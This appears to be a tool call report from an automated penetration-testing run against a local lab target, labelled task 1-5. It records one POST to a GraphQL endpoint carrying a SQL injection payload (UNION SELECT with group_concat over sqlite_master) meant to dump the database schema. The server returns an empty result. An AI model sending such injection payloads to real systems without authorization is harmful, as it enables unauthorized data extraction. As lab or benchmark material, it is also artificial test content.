# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_dump_all_sqlite_master
- **Call ID**: 3IiaOOvMSfwvRbusEgqq6pL0YYg

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT 1,2,(SELECT group_concat(sql,char(10)) FROM sqlite_master),4-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (364 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 132

{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,(SELECT group_concat(sql,char(10)) FROM sqlite_master),4-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 268ns, connect: 297.731µs, server: 6.385017ms, total: 6.961703ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-844286651.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:03:29 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
